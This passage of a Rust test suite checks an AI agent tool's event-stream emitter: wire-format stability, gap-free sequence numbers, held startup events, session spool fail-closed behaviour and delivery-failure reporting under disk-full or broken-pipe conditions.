        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::ProcessStart {
                model: "test-model".to_string(),
                provider: None,
                cwd: "/tmp".to_string(),
                version: "0.0.0-test".to_string(),
                interactive: true,
                pictures: false,
                skill_count: 0,
                skills: Vec::new(),
                instructions: Vec::new(),
                mcp_server_count: 0,
                mcp_servers: Vec::new(),
                mcp_servers_unlisted: 0,
                parent_call_id: None,
                input_events: false,
                facts: Default::default(),
            })
            .expect("emit");
        emitter
            .emit(&Event::TaskStart {
                task_number: 1,
                prompt: None,
                prompt_truncated: false,
                model: None,
                wake_source: None,
            })
            .expect("emit");
        emitter.emit(&Event::TurnStart { turn: 1 }).expect("emit");
        emitter
            .emit(&Event::ToolCall {
                id: "call_1".to_string(),
                name: "bash".to_string(),
                input: "ls".to_string(),
                step_id: None,
            })
            .expect("emit");
        emitter
            .emit(&Event::ToolResult {
                id: "call_1".to_string(),
                output: "ok".to_string(),
                is_error: false,
                status: None,
            })
            .expect("emit");
        emitter
            .emit(&Event::TurnEnd {
                stop_reason: "done".to_string(),
                cost_usd: Some(0.001),
                context_exhausted: false,
                usage: None,
            })
            .expect("emit");
        emitter
            .emit(&Event::TaskEnd {
                task_number: 1,
                turns: 1,
                cost_usd: Some(0.001),
                duration_secs: 1.0,
                exit_reason: None,
                usage: None,
            })
            .expect("emit");
        emitter
            .emit(&Event::ProcessEnd {
                tasks_completed: 1,
                total_cost_usd: Some(0.001),
                duration_secs: 1.0,
                exit_code: 0,
                reason: None,
                usage: None,
            })
            .expect("emit");

        // The base-commit (d48ee96d4, pre-P1a) wire lines for this lifecycle,
        // RAW — key order and bytes exactly as serialized, `ts` value replaced.
        // P1a adds `seq` as the first key. The baseline also includes the
        // later additive `process_start.pictures` capability.
        let base_lines: [&str; 8] = [
            r#"{"ts":"<TS>","agent":"test-agent","type":"process_start","model":"test-model","cwd":"/tmp","version":"0.0.0-test","interactive":true,"pictures":false,"skill_count":0,"mcp_server_count":0}"#,
            r#"{"ts":"<TS>","agent":"test-agent","type":"task_start","task_number":1}"#,
            r#"{"ts":"<TS>","agent":"test-agent","type":"turn_start","turn":1}"#,
            r#"{"ts":"<TS>","agent":"test-agent","type":"tool_call","id":"call_1","name":"bash","input":"ls"}"#,
            r#"{"ts":"<TS>","agent":"test-agent","type":"tool_result","id":"call_1","output":"ok","is_error":false}"#,
            r#"{"ts":"<TS>","agent":"test-agent","type":"turn_end","stop_reason":"done","cost_usd":0.001}"#,
            r#"{"ts":"<TS>","agent":"test-agent","type":"task_end","task_number":1,"turns":1,"cost_usd":0.001,"duration_secs":1.0}"#,
            r#"{"ts":"<TS>","agent":"test-agent","type":"process_end","tasks_completed":1,"total_cost_usd":0.001,"duration_secs":1.0,"exit_code":0}"#,
        ];
        let text = recorder.text();
        let raw: Vec<&str> = text.lines().collect();
        assert_eq!(
            raw.len(),
            base_lines.len(),
            "golden transcript length drifted"
        );
        for (seq, (line, base)) in raw.iter().zip(base_lines).enumerate() {
            let ts_start = line.find(r#""ts":""#).expect("ts present") + 6;
            let ts_end = ts_start + line[ts_start..].find('"').expect("ts closes");
            let normalized = format!("{}<TS>{}", &line[..ts_start], &line[ts_end..]);
            let expected = format!("{{\"seq\":{seq},{}", &base[1..]);
            assert_eq!(
                normalized, expected,
                "default wire line drifted beyond the additive seq"
            );
        }
    }

    #[test]
    fn seq_is_monotone_in_the_wire_lines() {
        let (emitter, recorder) = emitter();
        for turn in 0..5u32 {
            emitter
                .emit(&Event::TurnStart { turn })
                .expect("emit turn start");
        }
        let seqs: Vec<u64> = recorder
            .text()
            .lines()
            .map(|line| {
                let value: serde_json::Value = serde_json::from_str(line).expect("json");
                value["seq"].as_u64().expect("seq present")
            })
            .collect();
        assert_eq!(seqs, vec![0, 1, 2, 3, 4]);
        assert_eq!(emitter.last_seq(), 4);
    }

    /// chela#651 (Warden r21): a retried and a compacted turn carry no seq gap —
    /// `turn_retry` and `compact` take the same counter as every other event.
    #[test]
    fn seq_is_gap_free_across_turn_retry_and_compact() {
        let (emitter, recorder) = emitter();
        let events = [
            Event::TurnStart { turn: 1 },
            Event::TurnRetry {
                attempt: 1,
                max: 3,
                reason: "overloaded".to_string(),
                backoff_secs: 0.5,
            },
            Event::Compact {
                before_tokens: 900,
                after_tokens: 300,
            },
            Event::TurnRetry {
                attempt: 2,
                max: 3,
                reason: "overloaded".to_string(),
                backoff_secs: 1.0,
            },
            Event::TurnEnd {
                stop_reason: "done".to_string(),
                cost_usd: None,
                context_exhausted: false,
                usage: None,
            },
        ];
        for event in &events {
            emitter.emit(event).expect("emit");
        }
        let lines: Vec<serde_json::Value> = recorder
            .text()
            .lines()
            .map(|line| serde_json::from_str(line).expect("json"))
            .collect();
        let seqs: Vec<u64> = lines
            .iter()
            .map(|v| v["seq"].as_u64().expect("seq"))
            .collect();
        let types: Vec<&str> = lines
            .iter()
            .map(|v| v["type"].as_str().expect("type"))
            .collect();
        assert_eq!(seqs, vec![0, 1, 2, 3, 4]);
        assert_eq!(
            types,
            [
                "turn_start",
                "turn_retry",
                "compact",
                "turn_retry",
                "turn_end"
            ]
        );
    }

    fn warning(code: &str) -> Event {
        Event::Error {
            code: code.to_string(),
            fatal: false,
            message: format!("{code} during startup"),
            class: None,
        }
    }

    fn started() -> Event {
        Event::ProcessStart {
            model: "m".to_string(),
            provider: None,
            cwd: "/".to_string(),
            version: "0".to_string(),
            interactive: true,
            pictures: false,
            skill_count: 0,
            skills: Vec::new(),
            instructions: Vec::new(),
            mcp_server_count: 0,
            mcp_servers: Vec::new(),
            mcp_servers_unlisted: 0,
            parent_call_id: None,
            input_events: false,
            facts: Default::default(),
        }
    }

    /// chela#678 Invariant: with a hold, seq 0 is `process_start` even when
    /// startup events were emitted first; they follow it in their original order
    /// (ordering, never renumbering), and events after it are not held.
    #[test]
    fn held_startup_events_follow_process_start() {
        let (emitter, recorder) = emitter();
        emitter.hold_until_process_start();
        emitter.emit(&warning("policy_waived")).expect("held");
        emitter.emit(&warning("mcp_init_failed")).expect("held");
        assert_eq!(recorder.text(), "", "nothing is written during a hold");
        emitter.emit(&started()).expect("process_start");
        emitter
            .emit(&Event::TurnStart { turn: 1 })
            .expect("turn start");
        let lines: Vec<serde_json::Value> = recorder
            .text()
            .lines()
            .map(|line| serde_json::from_str(line).expect("json"))
            .collect();
        let shape: Vec<(u64, String)> = lines
            .iter()
            .map(|v| {
                let kind = v["code"].as_str().or(v["type"].as_str()).expect("type");
                (v["seq"].as_u64().expect("seq"), kind.to_string())
            })
            .collect();
        assert_eq!(
            shape,
            [
                (0, "process_start".to_string()),
                (1, "policy_waived".to_string()),
                (2, "mcp_init_failed".to_string()),
                (3, "turn_start".to_string()),
            ]
        );
        assert_eq!(emitter.last_seq(), 3);
    }

    /// Without a hold (every non-framed mode) nothing changes: events are
    /// written as they come, so a pre-start event keeps seq 0.
    #[test]
    fn without_a_hold_events_are_written_in_emit_order() {
        let (emitter, recorder) = emitter();
        emitter.emit(&warning("policy_waived")).expect("emit");
        emitter.emit(&started()).expect("emit");
        let types: Vec<String> = recorder
            .text()
            .lines()
            .map(|line| {
                let v: serde_json::Value = serde_json::from_str(line).expect("json");
                v["type"].as_str().expect("type").to_string()
            })
            .collect();
        assert_eq!(types, ["error", "process_start"]);
    }

    /// Fails its first write with ENOSPC, then records like a [`Recorder`].
    struct FailFirst {
        failed: bool,
        recorder: Recorder,
    }
    impl Write for FailFirst {
        fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
            if !self.failed {
                self.failed = true;
                return Err(std::io::Error::from_raw_os_error(28)); // ENOSPC
            }
            self.recorder.write(buf)
        }
        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    /// chela#678 review r1: a failed write while ending a hold neither drops the
    /// rest of the queue nor hides the failure — every held event is still
    /// attempted, and the first error is what the caller sees.
    #[test]
    fn a_failed_flush_write_keeps_the_queue_and_reports_the_failure() {
        let recorder = Recorder::default();
        let sink = FailFirst {
            failed: false,
            recorder: recorder.clone(),
        };
        let emitter = StreamEmitter::new(Box::new(sink), "test-agent");
        emitter.hold_until_process_start();
        emitter.emit(&warning("policy_waived")).expect("held");
        emitter.emit(&warning("bad_cwd")).expect("held");
        emitter.emit_lossy(&started());
        assert!(
            emitter.delivery_failed(),
            "the failed process_start write must surface as a delivery failure"
        );
        let codes: Vec<String> = recorder
            .text()
            .lines()
            .map(|line| {
                let v: serde_json::Value = serde_json::from_str(line).expect("json");
                v["code"].as_str().expect("code").to_string()
            })
            .collect();
        assert_eq!(
            codes,
            ["policy_waived", "bad_cwd"],
            "the queue is not dropped"
        );
    }

    #[test]
    fn seq_monotone_under_concurrent_heartbeat() {
        // The heartbeat thread holds a clone and emits concurrently; the lock
        // that serializes writes also serializes seq, so the merged stream has
        // NO duplicate and NO gap.
        let (emitter, recorder) = emitter();
        let heartbeat_emitter = emitter.clone();
        let handle = std::thread::spawn(move || {
            for _ in 0..50 {
                heartbeat_emitter.emit_lossy(&Event::Heartbeat {
                    heartbeat_unix_secs: 1,
                    context_pct: None,
                });
            }
        });
        for turn in 0..50u32 {
            emitter.emit(&Event::TurnStart { turn }).expect("emit");
        }
        handle.join().expect("heartbeat thread");
        // In WRITE order (no sorting): the lines as they landed must carry
        // 0, 1, 2, … — any seq assigned outside the write's critical section
        // shows up here as an out-of-order pair, not only as a gap.
        let seqs: Vec<u64> = recorder
            .text()
            .lines()
            .map(|line| {
                let value: serde_json::Value = serde_json::from_str(line).expect("json");
                value["seq"].as_u64().expect("seq present")
            })
            .collect();
        let expected: Vec<u64> = (0..100).collect();
        assert_eq!(
            seqs, expected,
            "seq must equal write order under concurrency"
        );
    }

    // Session-dir mode: the spool is authoritative, a write error is latched
    // fail-closed, and stdout carries nothing.
    #[test]
    fn session_spool_is_authoritative_and_stdout_silent() {
        let dir = std::env::temp_dir().join(format!(
            "chela-spool-test-{}-{}",
            line!(),
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        let emitter = StreamEmitter::session_spool(&dir, None, "test-agent").expect("open spool");
        emitter
            .emit(&Event::TurnStart { turn: 1 })
            .expect("emit to spool");
        emitter
            .emit(&Event::TurnStart { turn: 2 })
            .expect("emit to spool");
        let events = std::fs::read_to_string(dir.join("events.ndjson")).expect("spool");
        assert!(events.ends_with('\n'), "every spool line is complete");
        let seqs: Vec<u64> = events
            .lines()
            .map(|l| {
                serde_json::from_str::<serde_json::Value>(l).expect("json")["seq"]
                    .as_u64()
                    .expect("seq")
            })
            .collect();
        assert_eq!(seqs, vec![0, 1]);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    /// A file every write to fails: `/dev/full` (ENOSPC) on Linux; off Linux, which has
    /// no `/dev/full` (chela#1008), the write end of a pipe nobody reads (EPIPE).
    fn unwritable_file() -> std::fs::File {
        #[cfg(target_os = "linux")]
        return std::fs::OpenOptions::new()
            .write(true)
            .open("/dev/full")
            .expect("/dev/full");
        #[cfg(not(target_os = "linux"))]
        {
            use std::os::fd::FromRawFd;
            let mut fds = [0i32; 2];
            // SAFETY: pipe writes two fds into a valid array; the read end is closed at
            // once and the write end is owned by the returned File.
            unsafe {
                assert_eq!(libc::pipe(fds.as_mut_ptr()), 0, "pipe");
                libc::close(fds[0]);
                std::fs::File::from_raw_fd(fds[1])
            }
        }
    }

    #[cfg(unix)]
    #[test]
    fn spool_write_failure_latches_fail_closed() {
        // ENOSPC via RLIMIT_FSIZE=0 is the failure mode the plan names, and it
        // is per-process — so the write runs in a CHILD of this test binary
        // (the repo's own kill-9-recovery convention for process-scoped
        // failure injection), re-entering this test under an env flag.
        if std::env::var("CHELA_SPOOL_FAIL_CHILD").is_ok() {
            let dir = std::env::var("CHELA_SPOOL_FAIL_DIR").expect("dir passed to child");
            let emitter = StreamEmitter::session_spool(std::path::Path::new(&dir), None, "t")
                .expect("open spool");
            static HOOK_FIRED: AtomicBool = AtomicBool::new(false);
            emitter.set_spool_failure_hook(Box::new(|| {
                HOOK_FIRED.store(true, std::sync::atomic::Ordering::SeqCst)
            }));
            // Distinctive exit codes: an unmatched --exact filter would exit 0
            // having run nothing, which would launder this test into green.
            let first = emitter.emit(&Event::TurnStart { turn: 1 });
            if !matches!(&first, Err(error) if error.raw_os_error() == Some(libc::EFBIG)) {
                let _ = writeln!(
                    std::io::stderr(),
                    "child: first emit was not EFBIG: {first:?}"
                );
                std::process::exit(8);
            }
            if !emitter.spool_failed() {
                std::process::exit(9);
            }
            // The session's stop-acting hook (cancel turn + halt input) fired.
            if !HOOK_FIRED.load(std::sync::atomic::Ordering::SeqCst) {
                std::process::exit(12);
            }
            // The "disk recovers": lift the file-size limit. The latch must
            // still refuse — no later event (turn_end, input_ack) ever lands.
            let unlimited = libc::rlimit {
                rlim_cur: libc::RLIM_INFINITY,
                rlim_max: libc::RLIM_INFINITY,
            };
            if unsafe { libc::setrlimit(libc::RLIMIT_FSIZE, &unlimited) } != 0 {
                std::process::exit(10);
            }
            let later = emitter.emit(&Event::TurnEnd {
                stop_reason: "done".to_string(),
                cost_usd: None,
                context_exhausted: false,
                usage: None,
            });
            let written = std::fs::metadata(std::path::Path::new(&dir).join("events.ndjson"))
                .map(|m| m.len())
                .unwrap_or(u64::MAX);
            if later.is_ok() || written != 0 {
                let _ = writeln!(
                    std::io::stderr(),
                    "child: latch leaked: later={later:?} spool bytes={written}"
                );
                std::process::exit(11);
            }
            std::process::exit(7);
        }
        let dir = std::env::temp_dir().join(format!(
            "chela-spool-fail-{}-{}",
            line!(),
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        let mut command = std::process::Command::new(std::env::current_exe().expect("exe"));
        command
            .arg("tests::spool_write_failure_latches_fail_closed")
            .arg("--exact")
            .arg("--nocapture")
            .env("CHELA_SPOOL_FAIL_CHILD", "1")
            .env("CHELA_SPOOL_FAIL_DIR", &dir)
            .stdout(std::process::Stdio::null())
            // L2 I2: stderr is UNWRITABLE (ENOSPC), as kernel.log is on a full
            // disk — the fail-closed path must still latch, fire the hook and
            // reach exit 7; a panicking diagnostic would end the child at 101.
            .stderr(unwritable_file());
        #[cfg(unix)]
        {
            use std::os::unix::process::CommandExt;
            unsafe {
                command.pre_exec(|| {
                    // Soft limit 0, hard limit unlimited, so the child can
                    // lift it again to simulate the disk recovering.
                    let limit = libc::rlimit {
                        rlim_cur: 0,
                        rlim_max: libc::RLIM_INFINITY,
                    };
                    if libc::setrlimit(libc::RLIMIT_FSIZE, &limit) != 0 {
                        return Err(std::io::Error::last_os_error());
                    }
                    // SIGXFSZ ignored, as `chela`'s session mode does at
                    // startup (session_mode::prepare_process_signals): the over-limit
                    // write returns EFBIG instead of killing the process.
                    libc::signal(libc::SIGXFSZ, libc::SIG_IGN);
                    Ok(())
                });
            }
        }
        let status = command.status().expect("run child");
        assert_eq!(
            status.code(),
            Some(7),
            "child exit codes: 7 = EFBIG, latched, hook fired, nothing written after the limit \
             was lifted; 8 = first write not EFBIG; 9 = not latched; 11 = a later event \
             landed; 12 = failure hook not fired; anything else (an unmatched filter exits 0) is a failure"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn session_dir_validation_rejects_world_writable_parent_without_sticky() {
        let base = std::env::temp_dir().join(format!(
            "chela-spool-valid-{}-{}",
            line!(),
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(&base).expect("base");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&base, std::fs::Permissions::from_mode(0o777)).expect("chmod");
        }
        let candidate = base.join("session");
        let result = super::session_spool::session::SessionSpool::open(&candidate, None);
        assert!(
            result.is_err(),
            "world-writable non-sticky parent must reject"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn session_dir_validation_rejects_existing_dir_and_chela_home() {
        let base = std::env::temp_dir().join(format!(
            "chela-spool-valid2-{}-{}",
            line!(),
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(&base).expect("base");
        let candidate = base.join("session");
        std::fs::create_dir(&candidate).expect("exists");
        assert!(
            super::session_spool::session::SessionSpool::open(&candidate, None).is_err(),
            "an existing dir must reject — a new session needs a fresh dir"
        );
        let home_candidate = base.join("inside-home");
        assert!(
            super::session_spool::session::SessionSpool::open(&home_candidate, Some(&base))
                .is_err(),
            "inside $CHELA_HOME must reject"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn emits_one_json_object_per_line() {
        let (emitter, recorder) = emitter();
        emitter.emit(&Event::TurnStart { turn: 1 }).expect("emit");
        emitter
            .emit(&Event::Message {
                text: "OK".to_string(),
            })
            .expect("emit");

        let text = recorder.text();
        let lines: Vec<&str> = text.lines().collect();
        assert_eq!(lines.len(), 2, "one line per event: {text:?}");
        for line in &lines {
            serde_json::from_str::<serde_json::Value>(line)
                .unwrap_or_else(|error| panic!("line is not valid JSON ({error}): {line}"));
        }
    }

    #[test]
    fn model_switch_event_serializes() {
        // chela#518: the /model audit-trail event must hit the wire with the
        // snake_case type tag and both endpoints.
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::ModelSwitch {
                from: "chatgpt-codex/gpt-5.5".to_string(),
                to: "claude-sonnet-5".to_string(),
            })
            .expect("emit");
        let value: serde_json::Value = serde_json::from_str(&recorder.text()).expect("valid json");
        assert_eq!(value["type"], "model_switch");
        assert_eq!(value["from"], "chatgpt-codex/gpt-5.5");
        assert_eq!(value["to"], "claude-sonnet-5");
    }

    /// chela#51: the success shape carries every field; a failure carries only `id`, `code`
    /// and the target's `provider` — optional members are absent (not null) and there is no
    /// free-text `message`. Mutant: drop a `skip_serializing_if`.
    #[test]
    fn model_switch_result_serializes_success_and_failure_shapes() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::ModelSwitchResult {
                id: "s3".to_string(),
                code: "switched".to_string(),
                from: Some("claude-opus-5".to_string()),
                to: Some("codex/example".to_string()),
                provider: Some("codex".to_string()),
                provider_changed: Some(true),
                in_chain: Some(false),
                auth: Some("ok".to_string()),
                pictures: Some(false),
            })
            .expect("emit");
        emitter
            .emit(&Event::ModelSwitchResult {
                id: "s4".to_string(),
                code: "sign_in_required".to_string(),
                from: None,
                to: None,
                provider: Some("codex".to_string()),
                provider_changed: None,
                in_chain: None,
                auth: None,
                pictures: None,
            })
            .expect("emit");
        let text = recorder.text();
        let mut lines = text.lines();
        let ok: serde_json::Value =
            serde_json::from_str(lines.next().expect("line")).expect("json");
        let fail: serde_json::Value =
            serde_json::from_str(lines.next().expect("line")).expect("json");
        assert_eq!(ok["type"], "model_switch_result");
        assert_eq!(ok["id"], "s3");
        assert_eq!(ok["code"], "switched");
        assert_eq!(ok["from"], "claude-opus-5");
        assert_eq!(ok["to"], "codex/example");
        assert_eq!(ok["provider"], "codex");
        assert_eq!(ok["provider_changed"], true);
        assert_eq!(ok["in_chain"], false);
        assert_eq!(ok["auth"], "ok");
        assert_eq!(ok["pictures"], false);
        assert_eq!(fail["type"], "model_switch_result");
        assert_eq!(fail["code"], "sign_in_required");
        assert_eq!(fail["provider"], "codex");
        for absent in [
            "from",
            "to",
            "provider_changed",
            "in_chain",
            "auth",
            "pictures",
            "message",
        ] {
            assert!(
                fail.get(absent).is_none(),
                "{absent} must be absent: {fail}"
            );
        }
    }

    #[test]
    fn every_event_carries_a_snake_case_type_tag() {
        let (emitter, recorder) = emitter();
        let events = [
            Event::TurnStart { turn: 1 },
            Event::ToolCall {
                id: "t1".to_string(),
                name: "read_file".to_string(),
                input: "{}".to_string(),
                step_id: None,
            },
            Event::ToolResult {
                id: "t1".to_string(),
                output: "contents".to_string(),
                is_error: false,
                status: None,
            },
            Event::PolicyBlock {
                policy_id: "headless".to_string(),
                reason: "bash is not permitted".to_string(),
            },
            Event::Message {
                text: "hi".to_string(),
            },
            Event::Heartbeat {
                heartbeat_unix_secs: 1,
                context_pct: Some(12),
            },
            Event::TurnEnd {
                stop_reason: "done".to_string(),
                cost_usd: Some(0.01),
                context_exhausted: false,
                usage: None,
            },
            Event::Error {
                code: "provider_auth".to_string(),
                fatal: true,
                message: "no credential".to_string(),
                class: None,
            },
        ];
        for event in &events {
            emitter.emit(event).expect("emit");
        }

        let types: Vec<String> = recorder
            .text()
            .lines()
            .map(|line| {
                serde_json::from_str::<serde_json::Value>(line).expect("json")["type"]
                    .as_str()
                    .expect("type tag")
                    .to_string()
            })
            .collect();
        assert_eq!(
            types,
            vec![
                "turn_start",
                "tool_call",
                "tool_result",
                "policy_block",
                "message",
                "heartbeat",
                "turn_end",
                "error"
            ]
        );
    }

    #[test]
    fn policy_block_serialises_with_the_expected_shape() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::PolicyBlock {
                policy_id: "headless".to_string(),
                reason: "bash is not permitted".to_string(),
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "policy_block");
        assert_eq!(value["policy_id"], "headless");
        assert_eq!(value["reason"], "bash is not permitted");
    }

    #[test]
    fn optional_fields_are_omitted_rather_than_null() {
        // `context_pct: None` means "not measured". Emitting null or 0 would assert a
        // measurement that was never taken.
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::Heartbeat {
                heartbeat_unix_secs: 7,
                context_pct: None,
            })
            .expect("emit");
        emitter
            .emit(&Event::TurnEnd {
                stop_reason: "done".to_string(),
                cost_usd: None,
                context_exhausted: false,
                usage: None,
            })
            .expect("emit");

        let text = recorder.text();
        assert!(!text.contains("context_pct"), "{text}");
        assert!(!text.contains("cost_usd"), "{text}");
        assert!(!text.contains("context_exhausted"), "{text}");
        assert!(!text.contains("null"), "{text}");
    }

    #[test]
    fn context_exhausted_is_on_the_wire_when_true_and_absent_when_false() {
        // The whole point of chela#35: both facts travel, independently. The pairing matters
        // more than either half — `stop_reason` carried only one of them before, so the two
        // exhausted rows below were indistinguishable on the wire.
        let (emitter, recorder) = emitter();
        for (stop_reason, exhausted) in [
            ("done", true),
            ("assistant_stopped", true),
            ("done", false),
            ("assistant_stopped", false),
        ] {
            emitter
                .emit(&Event::TurnEnd {
                    stop_reason: stop_reason.to_string(),
                    cost_usd: None,
                    context_exhausted: exhausted,
                    usage: None,
                })
                .expect("emit");
        }

        let text = recorder.text();
        let lines: Vec<&str> = text.lines().collect();
        assert_eq!(lines.len(), 4);
        assert!(lines[0].contains(r#""stop_reason":"done""#), "{}", lines[0]);
        assert!(
            lines[0].contains(r#""context_exhausted":true"#),
            "{}",
            lines[0]
        );
        assert!(
            lines[1].contains(r#""stop_reason":"assistant_stopped""#)
                && lines[1].contains(r#""context_exhausted":true"#),
            "{}",
            lines[1]
        );
        // Absent, not `false`: `skip_serializing_if` is what keeps the ordinary event small.
        assert!(!lines[2].contains("context_exhausted"), "{}", lines[2]);
        assert!(!lines[3].contains("context_exhausted"), "{}", lines[3]);
        // ...and the two exhausted rows differ, which is the regression under test.
        assert_ne!(lines[0], lines[1]);
    }

    #[test]
    fn tool_result_output_is_passed_through_unmodified() {
        // Rendering and truncation belong to chela-context. If this test starts failing
        // because transport shortened the string, the logic is in the wrong crate.
        let long = "x".repeat(50_000);
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::ToolResult {
                id: "t1".to_string(),
                output: long.clone(),
                is_error: false,
                status: None,
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["output"].as_str().expect("output"), long);
    }

    /// Sink that always fails with ENOSPC, to model a full disk or closed descriptor.
    struct FullSink;
    impl Write for FullSink {
        fn write(&mut self, _buf: &[u8]) -> std::io::Result<usize> {
            Err(std::io::Error::from_raw_os_error(28)) // ENOSPC
        }
        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    /// Sink that fails with EPIPE — the consumer walked away.
    struct BrokenSink;
    impl Write for BrokenSink {
        fn write(&mut self, _buf: &[u8]) -> std::io::Result<usize> {
            Err(std::io::Error::new(std::io::ErrorKind::BrokenPipe, "gone"))
        }
        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    #[test]
    fn an_undeliverable_event_is_recorded_not_swallowed() {
        // emit_lossy used to discard the Result while the caller derived its exit code from
        // the logical outcome, so a completed turn could exit 0 with the consumer never having
        // received turn_end.
        let emitter = StreamEmitter::new(Box::new(FullSink), "test-agent");
        assert!(!emitter.delivery_failed(), "clean before any emit");

        emitter.emit_lossy(&Event::TurnEnd {
            stop_reason: "done".to_string(),
            cost_usd: None,
            context_exhausted: false,
            usage: None,
        });

        assert!(
            emitter.delivery_failed(),
            "an ENOSPC write must be recorded as a delivery failure"
        );

        // Lossy progress keeps the same accounting.
        let emitter = StreamEmitter::new(Box::new(FullSink), "test-agent");
        let progress = Event::ToolProgress {
            id: "call".into(),
            chunk: "visible".into(),
        };
        emitter.emit_open_progress(&progress, &AtomicBool::new(true));
        assert!(!emitter.delivery_failed(), "a closed call writes nothing");
        emitter.emit_open_progress(&progress, &AtomicBool::new(false));
        assert!(emitter.delivery_failed());

        // Recorded by the write itself, under the writer lock, not only by the accounting
        // after it: another thread may end the session in between.
        let emitter = StreamEmitter::new(Box::new(FullSink), "test-agent");
        let open = AtomicBool::new(false);
        assert!(emitter.emit_inner(&progress, false, Some(&open)).is_err());
        assert!(emitter.delivery_failed());
        let emitter = StreamEmitter::new(Box::new(BrokenSink), "test-agent");
        assert!(emitter.emit_inner(&progress, false, Some(&open)).is_err());
        assert!(!emitter.delivery_failed(), "the client stopped reading");
    }

    #[test]
    fn a_broken_pipe_is_not_a_delivery_failure() {
        // The consumer chose to stop reading — `| head` is the ordinary case. Failing the
        // process for that would break normal use.
        let emitter = StreamEmitter::new(Box::new(BrokenSink), "test-agent");
        emitter.emit_lossy(&Event::Message {
            text: "x".to_string(),
        });
        assert!(!emitter.delivery_failed());
    }

    #[test]
    fn delivery_state_is_shared_across_clones() {
        // The heartbeat thread holds a clone; a failure there must be visible to the caller
        // that decides the exit code.
        let emitter = StreamEmitter::new(Box::new(FullSink), "test-agent");
        let clone = emitter.clone();
        clone.emit_lossy(&Event::Heartbeat {
            heartbeat_unix_secs: 1,
            context_pct: None,
        });
        assert!(
            emitter.delivery_failed(),
            "failure must be visible through the original"
        );
    }

    #[test]
    fn a_noted_failure_is_visible_without_an_emit() {
        // Used for a panicked heartbeat thread, which is a delivery risk that is not itself
        // an emit error.
        let (emitter, _recorder) = emitter();
        assert!(!emitter.delivery_failed());
        emitter.note_delivery_failure();
        assert!(emitter.delivery_failed());
    }

    #[test]
    fn exit_codes_match_the_ari_spec() {
        assert_eq!(ExitCode::Clean.code(), 0);
        assert_eq!(ExitCode::TaskFailed.code(), 1);
        assert_eq!(ExitCode::PolicyBlock.code(), 2);
        assert_eq!(ExitCode::ProviderAuth.code(), 3);
        assert_eq!(ExitCode::ContextExhausted.code(), 4);
        assert_eq!(ExitCode::Migrated.code(), 5);
        assert_eq!(ExitCode::Budget.code(), 6);
        assert_eq!(ExitCode::Blocked.code(), 7);
        assert_eq!(ExitCode::Internal.code(), 10);
    }

    #[test]
    fn heartbeat_guard_stops_promptly_and_emits_nothing_when_short_lived() {
        let (emitter, recorder) = emitter();
        let started = std::time::Instant::now();
        {
            let _guard = emitter.start_heartbeat(Arc::new(AtomicU8::new(0)));
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        let elapsed = started.elapsed();

        // Dropping must not block for the interval.
        assert!(elapsed < HEARTBEAT_INTERVAL, "drop blocked for {elapsed:?}");
        // No heartbeat is due yet, so the stream must be empty rather than carry an
        // immediate beat that would misreport the cadence.
        assert_eq!(recorder.text(), "");
    }

    #[test]
    fn concurrent_emits_never_interleave_a_partial_line() {
        let (emitter, recorder) = emitter();
        let handles: Vec<_> = (0..8)
            .map(|n| {
                let emitter = emitter.clone();
                std::thread::spawn(move || {
                    for _ in 0..50 {
                        emitter
                            .emit(&Event::Message {
                                text: format!("thread-{n}"),
                            })
                            .expect("emit");
                    }
                })
            })
            .collect();
        for handle in handles {
            handle.join().expect("thread");
        }

        let text = recorder.text();
        let lines: Vec<&str> = text.lines().collect();
        assert_eq!(lines.len(), 400);
        for line in lines {
            serde_json::from_str::<serde_json::Value>(line)
                .unwrap_or_else(|error| panic!("interleaved line ({error}): {line}"));
        }
    }

    // --- chela#181: optional JSONL event-log file sink -----------------------------------

    #[test]
    fn disabled_log_writes_only_to_stdout_and_allocates_no_file_sink() {
        // `new()` (used by every test above and by `StreamEmitter::stdout()`) must leave
        // `log_file` unset — this is what makes the disabled path zero-overhead (AC4).
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::Message {
                text: "hi".to_string(),
            })
            .expect("emit");

        assert!(
            emitter.inner.lock().expect("lock").log_file.is_none(),
            "log_file must be None when no log path was configured"
        );
        assert!(recorder.text().contains(r#""type":"message""#));
    }

    #[test]
    fn enabled_log_tees_identical_jsonl_to_stdout_and_file() {
        let path = temp_log_path("tee");
        let file = File::create(&path).expect("create log file");
        let recorder = Recorder::default();
        let emitter = StreamEmitter {
            inner: Arc::new(Mutex::new(EmitterInner {
                stdout: Box::new(recorder.clone()),
                log_file: Some(BufWriter::new(file)),
                agent_id: "test-agent".to_string(),
                seq: 0,
                spool: None,
                held: None,
            })),
            delivery_failed: Arc::new(AtomicBool::new(false)),
            spool_failed: Arc::new(AtomicBool::new(false)),
            last_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            plan: Arc::default(),
            log_failed: Arc::new(AtomicBool::new(false)),
            strict: Arc::default(),
        };

        emitter.emit(&Event::TurnStart { turn: 1 }).expect("emit");
        emitter
